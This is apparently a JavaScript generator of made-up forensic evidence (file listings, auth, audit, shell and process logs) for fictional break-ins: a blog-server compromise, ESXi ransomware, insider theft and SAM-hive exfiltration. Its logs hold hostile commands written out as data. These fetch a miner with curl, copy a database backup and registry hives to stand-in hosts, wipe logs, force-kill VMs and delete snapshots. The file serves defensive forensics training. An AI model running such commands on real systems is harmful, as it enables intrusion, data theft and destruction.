        file("/home/m.madeup/.ssh/authorized_keys", 200, old, old, "-rw-------");
        file("/home/m.madeup/.ssh/known_hosts", 900, dec(15, "02:22:10"), old);
        file("/home/m.madeup/.bash_history", 2200, dec(15, "02:41:00"), old, "-rw-------");
        file("/root/.ssh/authorized_keys", 400, dec(15, "02:15:05"), old, "-rw-------");
        for (const [name, when] of [["auth.log", dec(15, "03:00:00")], ["audit/audit.log", dec(15, "03:00:00")], ["syslog", dec(15, "02:41:20")], ["wtmp", dec(15, "02:41:20")], ["nginx/error.log", dec(15, "03:00:00")]]) file("/var/log/" + name, name === "syslog" || name === "wtmp" ? 0 : between(1e3, 2e6), when, old, "-rw-r-----"); // emptied
        // What the intruder left.
        file("/tmp/.x/kworker", 4.2e6, dec(14, "03:20:12"), dec(14, "03:20:12"), "-rwxr-xr-x");
        file("/tmp/.x/config.json", 800, dec(14, "03:20:30"));
        file("/var/spool/cron/crontabs/tomcat", 90, dec(14, "03:22:00"), dec(14, "03:22:00"), "-rw-------");
        file("/home/support/.bash_logout", 220, dec(15, "02:14:31"));
        // The blog's visitors. No random numbers are shared with the Windows stories.
        const pages = ["/roller/main/", "/roller/main/entry/spring_opening", "/roller/main/entry/a_new_kiln", "/roller/main/entry/market_dates", "/roller/main/category/News", "/roller/main/feed/entries/atom", "/roller/theme/style.css", "/roller/theme/logo.png", "/favicon.ico"];
        const EVIL = "203.0.113.44";
        for (const day of [13, 14, 15]) {
          const requests = [];
          for (let i = 0; i < 180; i++) requests.push({ t: clock(between(7, 22)), ip: `192.0.2.${between(100, 160)}`, page: pages[between(0, pages.length - 1)] });
          for (let i = 0; i < 4; i++) requests.push({ t: `0${i + 1}:1${i}:00`, ip: "192.0.2.10", page: "/robots.txt", status: 404, ua: "Mozilla/5.0 (compatible; ExampleBot/1.0; +http://www.example.com/bot)" });
          // Any web server is asked for pages it does not have, all day.
          for (const [i, page] of ["/wp-login.php", "/.env", "/phpmyadmin/", "/admin/config.php", "/.git/config"].entries()) requests.push({ t: `11:2${i}:0${i}`, ip: "198.51.100.23", page, status: 404, times: 8, every: 2 });
          requests.push({ t: "09:05:00", ip: "10.0.0.5", page: "/roller/roller-ui/login.rol" }, { t: "09:05:09", ip: "10.0.0.5", method: "POST", page: "/roller/roller_j_security_check", status: 302 });
          if (day === 14) requests.push({ t: "03:05:02", ip: EVIL, page: "/roller/main/" }, { t: "03:05:30", ip: EVIL, page: "/roller/roller-ui/login.rol" }, { t: "03:07:12", ip: EVIL, method: "POST", page: "/roller/roller-services/xmlrpc", status: 500, times: 3, every: 11 },
            { t: "03:08:05", ip: EVIL, method: "POST", page: "/roller/roller-services/xmlrpc", times: 9, every: 70 });
          if (weblog) logs.push([`var/log/tomcat10/localhost_access_log.${dec(day, "").trim()}.txt`, weblog.apache({ day: dec(day, "").trim(), quiet: 0, requests: requests.sort((a, b) => (a.t < b.t ? -1 : 1)) })]);
          file(`/var/log/tomcat10/localhost_access_log.${dec(day, "").trim()}.txt`, between(3e4, 9e4), dec(day, "23:59:50"), dec(day, "00:00:02"));
        }
        if (linux) {
          const t = (day, time) => seconds(dec(day, time)), auth = [], say = (day, time, text) => auth.push({ t: t(day, time), say: text });
          // Ordinary: the administrator from inside with a key, updates, and the nightly jobs. The internet guesses at passwords.
          for (const day of [10, 11, 12, 13]) {
            auth.push({ t: t(day, "09:02:00"), in: "m.madeup", ip: "10.0.0.5", key: true }, { t: t(day, "09:04:00"), sudo: "/usr/bin/apt update", who: "m.madeup" }, { t: t(day, "09:06:00"), sudo: "/usr/bin/systemctl restart tomcat", who: "m.madeup" });
            say(day, "02:00:01", "CRON[811]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)");
            auth.push({ t: t(day, "04:30:00"), wrong: "root", ip: "198.51.100.23", times: 20, every: 4 }, { t: t(day, "04:32:00"), wrong: "admin", ip: "198.51.100.23", times: 15, every: 5, unknown: true });
          }
          auth.push({ t: t(15, "02:10:11"), in: "m.madeup", ip: EVIL },
            { t: t(15, "02:14:02"), sudo: "/usr/sbin/useradd -m -s /bin/bash support", who: "m.madeup" }, { t: t(15, "02:14:03"), made: "support" },
            { t: t(15, "02:14:40"), sudo: "/usr/sbin/usermod -aG sudo support", who: "m.madeup" }, { t: t(15, "02:14:41"), group: "sudo", who: "support" },
            { t: t(15, "02:15:05"), sudo: "/usr/bin/tee -a /root/.ssh/authorized_keys", who: "m.madeup" },
            { t: t(15, "02:41:20"), sudo: "/usr/bin/truncate -s 0 /var/log/wtmp /var/log/syslog", who: "m.madeup" });
          logs.push(["var/log/auth.log", linux.auth({ host: "blog01", style: "new", entries: auth })]);
          const cmd = (day, time, run, more = {}) => ({ t: t(day, time), run, uid: 997, who: "tomcat", dir: "/opt/tomcat", ...more });
          const audit = [];
          for (const day of [10, 11, 12, 13, 14, 15]) audit.push(cmd(day, "02:00:05", ["mysqldump", "--single-transaction", "-h", "10.0.0.20", "-u", "roller", "roller"], { uid: 0, who: "root", dir: "/root" }), cmd(day, "02:00:30", ["gzip", "-9"], { uid: 0, who: "root", dir: "/root" }));
          audit.push(cmd(14, "03:09:04", ["sh", "-c", "id"]), cmd(14, "03:09:20", ["uname", "-a"]), cmd(14, "03:09:41", ["cat", "/etc/passwd"]),
            cmd(14, "03:11:02", ["cat", "/opt/tomcat/webapps/roller/WEB-INF/classes/roller-custom.properties"]),
            cmd(14, "03:20:08", ["curl", "-s", "-o", "/tmp/.x/kworker", "http://198.51.100.61/kw"]), cmd(14, "03:20:12", ["chmod", "+x", "/tmp/.x/kworker"]),
            cmd(14, "03:20:31", ["/tmp/.x/kworker", "-o", "stratum+tcp://pool.example.net:3333"], { exe: "/tmp/.x/kworker" }),
            cmd(14, "03:22:00", ["sh", "-c", "echo '*/15 * * * * /tmp/.x/kworker' | crontab -"]));
          logs.push(["var/log/audit/audit.log", linux.audit({ entries: audit })]);
          // The administrator's history, with times: ordinary work, then what somebody with their password typed.
          const typed = (day, time, text) => ({ t: t(day, time), text });
          logs.push(["home/m.madeup/.bash_history", linux.history({ commands: [
            typed(10, "09:03:00", "sudo apt update"), typed(10, "09:05:00", "sudo systemctl restart tomcat"), typed(11, "09:10:00", "df -h"), typed(12, "09:08:00", "tail -n 50 /var/log/nginx/error.log"), typed(13, "09:12:00", "ls -l /var/backups/blog"),
            typed(15, "02:10:40", "id"), typed(15, "02:11:02", "sudo -l"), typed(15, "02:12:30", "cat /opt/tomcat/webapps/roller/WEB-INF/classes/roller-custom.properties"),
            typed(15, "02:22:10", "ssh m.madeup@10.0.0.20"), typed(15, "02:31:00", "scp m.madeup@10.0.0.20:/var/backups/roller.sql.gz drop@203.0.113.60:in/"), typed(15, "02:40:55", "unset HISTFILE")] })]);
          logs.push(["var/spool/cron/crontabs/tomcat", lines(["# DO NOT EDIT THIS FILE - edit the master and reinstall.", "*/15 * * * * /tmp/.x/kworker"])]);
          logs.push(["root/.ssh/authorized_keys", lines(["ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAImadeupkeyformadeuptest backup@example.net", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAImadeupkeythatwasaddedlater support@example.net"])]);
        }
        return { list, logs };
      },
    },
    {
      id: "esxi", title: "The host under the servers (ESXi)", days: "18 March", tag: "VMware ESXi", linux: true,
      line: "Somebody with the root password of the host that runs the other servers switches them off and locks their disks. Modelled on public reports of ransomware against VMware ESXi in general.",
      steps: [
        ["Wed 18 Mar, 01:38", "root signs in to the host's web page from 10.0.0.31, a workstation inside, and SSH is switched on."],
        ["01:44", "root signs in over SSH from the same address."],
        ["01:50", "The virtual machines are listed."],
        ["02:00", "The host is told to run programs nobody has signed for, and every running machine is switched off by force."],
        ["02:05", "The machines' snapshots are removed."],
        ["02:10", "A program, /tmp/enc, is run over the datastore. The machines' disks end .locked, with a note beside them."],
        ["02:30", "The host's vmkernel log is deleted."],
      ],
      nix() {
        const linux = made("linux"), list = [], logs = [], STORE = "/vmfs/volumes/datastore1", file = (path, bytes, changed, created = changed, mode) => list.push([path, bytes, changed, created, mode]);
        const old = "2025-02-11 10:00:00";
        for (const name of ["passwd", "shadow", "hosts", "resolv.conf", "vmware/hostd/config.xml", "vmware/esx.conf", "ssh/sshd_config"]) file("/etc/" + name, between(200, 4e4), old);
        for (const name of ["esxcli", "vim-cmd", "vmkfstools", "sh", "chmod", "rm"]) file("/bin/" + name, between(3e4, 2e6), old, old, "-rwxr-xr-x");
        for (const vm of ["dc01", "fileserver", "sql01", "web01"]) {
          const at_ = `${STORE}/${vm}/${vm}`;
          file(at_ + ".vmx", 3000, "2026-03-18 02:00:30", old);
          for (const [ending, size] of [[".vmdk", 600], ["-flat.vmdk", between(4e10, 2e11)], [".nvram", 8000]]) file(at_ + ending + ".locked", size, "2026-03-18 02:1" + between(0, 4) + ":0" + between(0, 9), old);
          file(`${STORE}/${vm}/HOW_TO_RECOVER.txt`, 1800, "2026-03-18 02:14:50");
          file(`${STORE}/${vm}/vmware.log`, 4e5, "2026-03-18 02:00:20", old);
        }
        file("/tmp/enc", 7e5, "2026-03-18 02:09:40", "2026-03-18 02:09:40", "-rwxr-xr-x");
        for (const name of ["auth.log", "shell.log", "hostd.log", "vobd.log"]) file("/var/run/log/" + name, between(3e4, 2e6), "2026-03-18 03:00:00", old);
        if (linux) {
          const t = (day, time) => seconds(d(day, time)), iso = (day, time) => d(day, time).replace(" ", "T") + ".000Z";
          const hostd = (day, time, n, text) => `${iso(day, time)} info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr opID=${n}] Event ${n} : ${text}`;
          logs.push(["var/run/log/auth.log", linux.auth({ style: "esxi", entries: [{ t: t(11, "09:30:00"), in: "root", ip: "10.0.0.15" }, { t: t(18, "01:44:10"), in: "root", ip: "10.0.0.31" }] })]);
          // Ordinary: vCenter and the administrator, the week before. Then what was done with the root password.
          logs.push(["var/run/log/hostd.log", lines([hostd(11, "09:28:00", 90, "User root@10.0.0.15 logged in as Mozilla/5.0"), hostd(17, "23:00:00", 95, "User vpxuser@10.0.0.2 logged in as VMware-client/8.0"), hostd(18, "01:38:12", 101, "User root@10.0.0.31 logged in as Mozilla/5.0")])]);
          logs.push(["var/run/log/vobd.log", lines([`${iso(18, "01:40:05")}: [UserLevelCorrelator] 100us: [esx.audit.ssh.enabled] SSH access has been enabled.`])]);
          const typed = (day, time, text) => ({ t: t(day, time), text });
          logs.push(["var/run/log/shell.log", linux.shell({ entries: [typed(11, "09:31:00", "esxcli system version get"), typed(11, "09:32:10", "df -h"), typed(18, "01:50:02", "esxcli vm process list"), typed(18, "01:50:20", "vim-cmd vmsvc/getallvms"),
            typed(18, "02:00:05", "esxcli system settings kernel set -s execInstalledOnly -v FALSE"), ...[2101, 2102, 2103, 2104].map((n, i) => typed(18, `02:00:${two(20 + i * 3)}`, "esxcli vm process kill --type=force --world-id=" + n)),
            ...[1, 2, 3, 4].map((n, i) => typed(18, `02:05:${two(10 + i * 4)}`, "vim-cmd vmsvc/snapshot.removeall " + n)), typed(18, "02:09:45", "chmod +x /tmp/enc"), typed(18, "02:10:00", `/tmp/enc ${STORE}`), typed(18, "02:30:00", "rm -f /var/log/vmkernel.log")] })]);
        }
        return { list, logs };
      },
    },
    // An ordinary machine on which nothing happened, to try the findings and an AI review on. It is not in the list
    // of break-ins the start page shows.
    {
      id: "quiet", title: "An ordinary week (nothing happened)", days: "12 March", hidden: true,
      line: "The server with its usual week: people at work, updates, the nightly backup, the IT supplier on TeamViewer and an administrator at PowerShell.",
      took: [12, 10, /^$/],
      steps: [],
      tell() {
        server({ end: 13, typed: d(12, "10:20:00"), web: [12, {}], support: [d(12, "14:40:00"), d(12, "14:41:00"), d(12, "14:00:00")] });
        ran("powershell.exe", "2023-01-01 10:00:00", d(12, "10:20:00")); ran("mmc.exe", d(12, "10:12:00"));
        add("Program Files\\Example Monitoring", "monitor-agent.exe", 6e6, d(4, "14:05:00"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\";
        x.actor = A;
        x.msi(at(4, "14:05:00"), A, "Example Monitoring Agent", "3.2.0", "Example Software Ltd");
        x.signIn(at(12, "10:05:12"), A, 10, "10.0.0.15"); x.session(A, at(12, "10:05:14"), at(12, "10:31:00"), "10.0.0.15");
        x.history(A, ["Get-Service", "Get-EventLog -LogName System -Newest 20", "Get-SmbShare", "ipconfig /all", "Get-HotFix | Sort-Object InstalledOn", "Restart-Service -Name Spooler"]);
        x.shell(at(12, "10:12:30"), A, "Get-HotFix | Sort-Object InstalledOn");
        x.shell(at(12, "10:20:00"), A, "Restart-Service -Name Spooler");
        x.process(at(12, "10:12:00"), A, sys + "mmc.exe", "mmc.exe services.msc", DESKTOP);
        x.viewer.push({ id: "1002003004", name: "EXAMPLE-IT-SUPPORT", t: at(12, "14:00:00"), end: at(12, "14:40:00"), account: A, sort: "RemoteControl" });
        for (let day = 9; day <= 12; day++) x.served(day, [], 3000);
      },
    },
    {
      id: "insider", title: "Case one", days: "16 to 18 March", hidden: true,
      line: "Three days on the server.",
      took: [17, 18, /\\(Customers|Finance)\\/],
      steps: [],
      tell() {
        server({ end: 19 });
        add(home(S) + "\\Documents", "Resignation letter.docx", 24e3, d(16, "12:52:00"));
        ran("7z.exe", d(17, "18:21:40"), d(18, "17:36:10"));
        add(home(S) + "\\Desktop\\personal", "holiday_photos.zip", 11e8, d(17, "18:21:45"), d(17, "18:27:30"), "", "gone", d(18, "17:52:10"));
        add(home(S) + "\\Desktop\\personal", "recipes.zip", 4e8, d(18, "17:36:15"), d(18, "17:40:05"), "", "gone", d(18, "17:52:14"));
        add(roam(S) + "\\Microsoft\\Windows\\Recent", "Removable Disk (E).lnk", 700, d(16, "17:50:20"), d(18, "17:45:00"));
        add(roam(S) + "\\Microsoft\\Windows\\Recent\\AutomaticDestinations", RECENT_LIST, 3e4, "2022-02-02 09:10:00", d(18, "17:50:00"));
        recent(S, 17, 18, ["Customers", "Accounts", "Finance", "Bank"]); papers(S, this, 5, d(18, "17:50:00"));
      },
      left(x) {
        const mine = `C:\\${home(S)}\\Desktop\\personal\\`, seven = "C:\\Program Files\\7-Zip\\7z.exe", chrome = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", cloud = "https://www.mycloudbox.example";
        x.actor = S;
        x.user(S).hand.push("chrome.exe", "7z.exe", "explorer.exe");
        x.search(S, at(16, "12:41:10"), "how much notice do I have to give");
        x.visit(S, at(16, "12:44:30"), "https://jobs.example.net/applications/offer-accepted", "Your application - offer accepted");
        x.search(S, at(16, "12:47:02"), "copy work contacts to personal cloud storage");
        x.usb("SanDisk", "Ultra", "4C530001230912117283", { first: at(16, "17:48:30"), last: at(18, "17:42:00"), out: at(18, "17:56:40") });
        x.typedPaths(S, ["C:\\Example Ltd\\Customers", "C:\\Example Ltd\\Finance", "E:\\"], at(17, "18:06:00"));
        x.process(at(17, "18:21:40"), S, seven, `7z.exe a "${mine}holiday_photos.zip" "C:\\Example Ltd\\Customers"`, DESKTOP);
        x.away.push([["This PC", "E:\\", "Mine"], at(17, "18:29:00")]);
        x.opened.push({ path: "E:\\Mine\\holiday_photos.zip", t: at(17, "18:33:12") }, { path: "E:\\Mine\\Customer price list.xlsx", t: at(17, "18:35:40") });
        x.visit(S, at(17, "18:39:05"), cloud + "/signin", "My Cloud Box - sign in");
        x.visit(S, at(17, "18:41:20"), cloud + "/upload/holiday_photos.zip", "Uploading holiday_photos.zip - My Cloud Box");
        x.sent(chrome, S, at(17, "18:41:20"), at(17, "19:25:00"), 11.4e8, 9e6);
        x.process(at(18, "17:36:10"), S, seven, `7z.exe a "${mine}recipes.zip" "C:\\Example Ltd\\Finance"`, DESKTOP);
        x.opened.push({ path: "E:\\Mine\\recipes.zip", t: at(18, "17:43:30") });
        x.visit(S, at(18, "17:44:50"), cloud + "/upload/recipes.zip", "Uploading recipes.zip - My Cloud Box");
        x.packed(S, [mine + "recipes.zip", mine + "holiday_photos.zip"], at(18, "17:36:10"));
        x.sent(chrome, S, at(18, "17:44:50"), at(18, "17:51:30"), 4.1e8, 4e6);
      },
    },
    {
      id: "gpo", title: "Case two", days: "23 to 24 March", hidden: true,
      line: "Two days on the server.",
      took: [24, 0, /\\(Finance|HR)\\/],
      steps: [],
      tell() {
        const CACHE = PD + "\\cache";
        server({ end: 25 });
        ran("wsmprovhost.exe", d(23, "22:53:30"), d(23, "23:14:00"));
        ran("wmiprvse.exe", "2023-03-05 10:00:00", d(23, "23:05:02"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(24, "00:58:00"));
        for (const [program, time] of [["whoami.exe", "22:54:05"], ["quser.exe", "22:54:31"], ["net.exe", "22:55:10"], ["tasklist.exe", "22:56:02"]]) ran(program, d(23, time));
        ran("reg.exe", d(23, "23:05:04"), d(23, "23:05:40"));
        ran("schtasks.exe", d(23, "23:12:10"));
        ran("tar.exe", d(24, "00:10:03")); ran("curl.exe", d(23, "23:20:12"), d(24, "00:36:00"));
        add(CACHE, "sm.dat", 65e3, d(23, "23:05:06"), d(23, "23:05:06"), "", "gone", d(24, "00:57:30"));
        add(CACHE, "sy.dat", 17e6, d(23, "23:05:42"), d(23, "23:05:42"), "", "gone", d(24, "00:57:31"));
        add(CACHE, "sync.cmd", 380, d(23, "23:11:20"));
        add(TASKS + "\\Microsoft\\Windows\\Maintenance", "CacheSync", 3300, d(23, "23:12:11"));
        add(CACHE, "q1.zip", 16e8, d(24, "00:10:05"), d(24, "00:28:40"), "", "gone", d(24, "00:57:35"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", cache = "C:\\ProgramData\\cache\\", winrm = sys + "wsmprovhost.exe", wmi = sys + "wbem\\WmiPrvSE.exe", from = "10.0.0.31", out = "https://storage.example.net/in/";
        x.actor = A;
        x.owners = { "tar.exe": "SYSTEM", "curl.exe": "SYSTEM" };
        x.signIn(at(23, "22:52:40"), A, 3, from, "WS01");
        x.process(at(23, "22:54:05"), A, sys + "whoami.exe", "whoami /groups", winrm);
        x.process(at(23, "22:54:31"), A, sys + "quser.exe", "quser", winrm);
        x.process(at(23, "22:55:10"), A, sys + "net.exe", "net group \"Domain Admins\" /domain", winrm);
        x.process(at(23, "22:56:02"), A, sys + "tasklist.exe", "tasklist /v", winrm);
        x.shell(at(23, "22:58:15"), A, "Get-ChildItem 'C:\\Example Ltd' | Select-Object Name, LastWriteTime");
        x.signIn(at(23, "23:04:55"), A, 3, from, "WS01");
        x.process(at(23, "23:05:02"), A, CMD, `cmd.exe /c reg.exe save HKLM\\SAM ${cache}sm.dat`, wmi);
        x.process(at(23, "23:05:40"), A, CMD, `cmd.exe /c reg.exe save HKLM\\SYSTEM ${cache}sy.dat`, wmi);
        x.shell(at(23, "23:11:20"), A, `Set-Content ${cache}sync.cmd 'rem made up'`);
        x.process(at(23, "23:12:10"), A, sys + "schtasks.exe", `schtasks.exe /create /tn \\Microsoft\\Windows\\Maintenance\\CacheSync /tr ${cache}sync.cmd /sc daily /st 00:10 /ru SYSTEM`, winrm);
        x.task("Microsoft\\Windows\\Maintenance\\CacheSync", { who: "SYSTEM", command: cache + "sync.cmd", args: "", trigger: "daily" });
        x.process(at(23, "23:20:12"), A, sys + "curl.exe", `curl.exe -T ${cache}sm.dat ${out}`, winrm);
        x.process(at(23, "23:20:30"), A, sys + "curl.exe", `curl.exe -T ${cache}sy.dat ${out}`, winrm);
        x.sent(sys + "curl.exe", A, at(23, "23:20:12"), at(23, "23:22:00"), 17.5e6, 4e4);
        x.process(at(24, "00:10:01"), "SYSTEM", CMD, `cmd.exe /c ${cache}sync.cmd`, sys + "svchost.exe");
        x.process(at(24, "00:10:03"), "SYSTEM", sys + "tar.exe", `tar.exe -a -c -f ${cache}q1.zip "C:\\Example Ltd\\Finance" "C:\\Example Ltd\\HR"`, CMD);
        x.process(at(24, "00:30:10"), "SYSTEM", sys + "curl.exe", `curl.exe -T ${cache}q1.zip ${out}`, CMD);
        x.looks(at(24, "00:30:11"), "SYSTEM", sys + "curl.exe", "storage.example.net", "198.51.100.62;");
        x.connected(at(24, "00:30:12"), "SYSTEM", sys + "curl.exe", "198.51.100.62", 443, "storage.example.net");
        x.sent(sys + "curl.exe", "SYSTEM", at(24, "00:30:10"), at(24, "00:56:00"), 16.2e8, 3e6);
      },
    },
    {
      id: "macro", title: "Case three", days: "4 to 5 March", hidden: true,
      line: "Two days on the server.",
      took: [4, 11, /^$/],
      steps: [],
      tell() {
        const APP = local(J) + "\\NoteSync", TEMP = local(J) + "\\Temp";
        server({ end: 6 });
        add(local(J) + "\\Microsoft\\Windows\\INetCache\\Content.Outlook\\QK3ZD81M", "Delivery_note_7731.iso", 24e5, d(4, "09:12:05"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(5, "08:31:00"));
        add(APP, "notesync.exe", 68e4, d(4, "09:13:14"));
        ran("notesync.exe", d(4, "09:13:16"), d(5, "08:32:04"));
        for (const [program, time] of [["whoami.exe", "11:31:08"], ["ipconfig.exe", "11:32:20"], ["net.exe", "11:33:41"], ["nltest.exe", "11:36:02"]]) ran(program, d(4, time));
        add(TEMP, "gpass.exe", 9e5, d(4, "11:41:50"), d(4, "11:41:50"), "", "gone", d(4, "11:42:20"));
        add(roam(J) + "\\Microsoft\\Windows\\Recent\\AutomaticDestinations", RECENT_LIST, 3e4, "2022-02-02 09:10:00", d(4, "09:13:05"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", app = `C:\\${local(J)}\\NoteSync\\notesync.exe`, temp = `C:\\${local(J)}\\Temp\\`, host = "cdn.assets-sync.example.net", address = "203.0.113.91";
        x.actor = J;
        x.user(J).hand.push("outlook.exe", "cmd.exe", "notesync.exe");
        x.opened.push({ path: "F:\\Delivery note 7731.pdf.lnk", t: at(4, "09:13:05"), drive: "cd", label: "DELIVERY", serial: "7731-0C0D", size: 2100 });
        x.away.push([["This PC", "F:\\"], at(4, "09:12:40")]);
        x.process(at(4, "09:13:10"), J, CMD, `cmd.exe /c copy F:\\data\\thumbs.dat ${app} && start "" ${app}`, DESKTOP);
        x.process(at(4, "09:13:16"), J, app, `"${app}"`, CMD);
        x.starts(J, "NoteSyncHelper", `"${app}" /quiet`, at(4, "09:13:40"));
        x.looks(at(4, "09:14:02"), J, app, host, address + ";");
        x.connected(at(4, "09:14:03"), J, app, address, 443, host);
        x.sent(app, J, at(4, "09:14:03"), at(4, "17:30:00"), 3e6, 11e6);
        x.process(at(4, "11:30:50"), J, CMD, "cmd.exe", app);
        x.process(at(4, "11:31:08"), J, sys + "whoami.exe", "whoami /all", CMD);
        x.process(at(4, "11:32:20"), J, sys + "ipconfig.exe", "ipconfig /all", CMD);
        x.process(at(4, "11:33:41"), J, sys + "net.exe", "net group \"domain admins\" /domian", CMD);
        x.process(at(4, "11:33:58"), J, sys + "net.exe", "net group \"domain admins\" /domain", CMD);
        x.process(at(4, "11:36:02"), J, sys + "nltest.exe", "nltest /domain_trusts", CMD);
        x.process(at(4, "11:42:05"), J, temp + "gpass.exe", "gpass.exe --help", CMD);
        x.caught(at(4, "11:42:12"), J, "HackTool:Win32/ExamplePassTool", temp + "gpass.exe");
        x.signIn(at(5, "08:31:40"), J, 2, "127.0.0.1", "FS01");
        x.process(at(5, "08:32:04"), J, app, `"${app}" /quiet`, DESKTOP);
        x.connected(at(5, "08:32:30"), J, app, address, 443, host);
        x.sent(app, J, at(5, "08:32:30"), at(5, "17:30:00"), 2e6, 1e6);
      },
    },
    {
      id: "busyit", title: "Case four", days: "12 March", hidden: true,
      line: "A day on the server.",
      took: [12, 10, /^$/],
      steps: [],
      tell() {
        server({ end: 13, typed: d(12, "16:40:00"), web: [12, {}], support: [d(12, "11:38:00"), d(12, "11:39:00"), d(12, "11:00:00")] });
        add("Tools\\Sysinternals", "PsExec64.exe", 8e5, "2024-06-10 09:30:00");
        ran("psexec64.exe", "2024-06-10 09:35:00", d(12, "09:41:00"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(12, "14:05:00")); ran("powershell.exe", "2023-01-01 10:00:00", d(12, "16:40:00"));
        ran("wbadmin.exe", "2024-02-10 10:00:00", d(12, "10:05:00")); ran("vssadmin.exe", "2024-02-10 10:02:00", d(12, "10:07:00"));
        ran("mmc.exe", d(12, "10:30:00"));
        add(local(A) + "\\Google\\Chrome\\User Data\\Default", "History", 4e5, "2024-02-02 10:00:00", d(12, "13:10:00"));
        add(home(A) + "\\Downloads", "Advanced_IP_Scanner_2.5.4594.1.exe", 21e6, d(12, "13:08:40"));
        add("Program Files (x86)\\Advanced IP Scanner", "advanced_ip_scanner.exe", 2e6, d(12, "13:10:20"));
        ran("advanced_ip_scanner.exe", d(12, "13:11:00"), d(12, "13:20:00"));
        add("Tools\\Scripts", "nas-nightly-copy.cmd", 420, d(12, "13:52:00"));
        ran("robocopy.exe", d(12, "14:05:02"), d(12, "14:05:02"));
        add(TASKS, "NAS nightly copy", 3300, d(12, "16:30:00"));
        add(home(A) + "\\Documents", "IT maintenance plan 12 March.docx", 31e3, d(10, "15:00:00"), d(12, "16:50:00"));
      },
      left(x) {
        const sys = "C:\\Windows\\System32\\", psexec = "C:\\Tools\\Sysinternals\\PsExec64.exe", scanner = "C:\\Program Files (x86)\\Advanced IP Scanner\\advanced_ip_scanner.exe", script = "C:\\Tools\\Scripts\\nas-nightly-copy.cmd", desk = "10.0.0.15";
        x.actor = A;
        x.user(A).hand.push("psexec64.exe", "advanced_ip_scanner.exe", "mmc.exe", "cmd.exe");
        x.signIn(at(12, "09:02:10"), A, 10, desk); x.session(A, at(12, "09:02:12"), at(12, "17:05:00"), desk);
        x.history(A, ["Get-HotFix | Sort-Object InstalledOn", "wbadmin get versions", "vssadmin list shadows", "cd C:\\Tools\\Sysinternals", ".\\PsExec64.exe \\\\WS01 ipconfig /all",
          "New-ADUser -Name svc_ldap -Description 'Printer scan to folder lookups'", "Get-ChildItem \\\\NAS01\\Backups\\FS01", "Get-ScheduledTask -TaskName 'NAS nightly copy'"]);
        x.process(at(12, "09:41:00"), A, psexec, "PsExec64.exe \\\\WS01 ipconfig /all", CMD);
        x.process(at(12, "10:05:00"), A, sys + "wbadmin.exe", "wbadmin get versions", CMD);
        x.process(at(12, "10:07:00"), A, sys + "vssadmin.exe", "vssadmin list shadows", CMD);
        x.shell(at(12, "10:30:30"), A, "New-ADUser -Name svc_ldap -Description 'Printer scan to folder lookups'");
        x.domainAccount(L, A, at(12, "10:30:32"), "Service Accounts", 1180, 4728);
        x.viewer.push({ id: "1002003004", name: "EXAMPLE-IT-SUPPORT", t: at(12, "11:00:00"), end: at(12, "11:38:00"), account: A, sort: "RemoteControl" });
        x.visit(A, at(12, "13:07:50"), "https://scanner.example.net/", "Advanced IP Scanner - download");
        x.got(A, at(12, "13:08:40"), "https://files.example.net/download/files/Advanced_IP_Scanner_2.5.4594.1.exe", 21e6);
        x.installed("Advanced IP Scanner 2.5", "2.5.4594.1", "Famatech", at(12, "13:10:22"), "C:\\Program Files (x86)\\Advanced IP Scanner\\");
        x.process(at(12, "13:11:00"), A, scanner, `"${scanner}"`, DESKTOP);
        x.shared(A, "\\\\NAS01\\Backups", at(12, "14:00:30"));
        x.process(at(12, "14:05:00"), A, CMD, `cmd.exe /c ${script}`, DESKTOP);
        x.process(at(12, "14:05:02"), A, sys + "robocopy.exe", "robocopy.exe \"C:\\Example Ltd\" \\\\NAS01\\Backups\\FS01 /MIR /R:1 /W:5 /LOG:C:\\Tools\\Scripts\\nas-copy.log", CMD);
        x.sent(sys + "robocopy.exe", A, at(12, "14:05:02"), at(12, "16:10:00"), 38e9, 12e7);
        x.skipped("C:\\Program Files\\Example Backup", at(12, "15:12:00"));
        x.task("NAS nightly copy", { who: A, command: script, args: "", trigger: "daily" });
      },
    },
  ];

  const HEADER = "EntryNumber,SequenceNumber,InUse,ParentEntryNumber,ParentSequenceNumber,ParentPath,FileName,Extension,FileSize,IsDirectory,IsAds,Created0x10,Created0x30,LastModified0x10,LastRecordChange0x10,LastAccess0x10";
  // An MFTECmd listing, so the demo has created and last opened times and deleted records. With no ``id`` it is the long one.
  // For a collection (``kept`` given) every folder has a line and a record number, as a real $MFT has, so the
  // change journal's records can be put in their folders, and ``kept`` is told each line that was written.
  function listing(id, kept) {
    const at = STORIES.findIndex((s) => s.id === id), chosen = STORIES[at] || STORIES.find((s) => s.id === "full");
    seed = 4242 + STORIES.indexOf(chosen);  // each one is the same every time
    if (chosen.linux) { // no Windows drive: the list is a bodyfile, and the records come beside it
      const got = chosen.nix(), text = bodyfile(got.list);
      return { name: `Made-up break-in, ${chosen.title}.txt`, text: () => text, logs: got.logs };
    }
    story = []; from = new Map(); moved = new Map();
    chosen.tell();
    let n = 0, entry = 100;
    const stamp = (text, zero) => (text ? `${text}.${zero ? "0000000" : 1000000 + (n++ * 7919) % 8999999}` : "");
    const quote = (text) => `"${text.replace(/"/g, '""')}"`;
    const old = "2019-12-07 09:00:00.1234567", dirs = new Map([["", 5]]), dirLines = [[5, 5, "True", 5, 5, '""', '"."', "", 0, "True", "False", old, "", old, old, ""].join(",")];
    const dir = (path) => {
      if (dirs.has(path)) return dirs.get(path);
      const cut = path.lastIndexOf("\\"), up = dir(cut < 0 ? "" : path.slice(0, cut)), number = entry++;
      dirs.set(path, number);
      dirLines.push([number, 1, "True", up, up === 5 ? 5 : 1, quote(cut < 0 ? "." : ".\\" + path.slice(0, cut)), quote(path.slice(cut + 1)), "", 0, "True", "False", old, "", old, old, ""].join(","));
      return number;
    };
    const line = (row) => {
      const [folder, name, bytes, created, changed, opened, flag, born, was] = row, dot = name.lastIndexOf("."), up = kept ? dir(folder) : 5;
      // Some deleted records have been used again since: only the change journal still has their names.
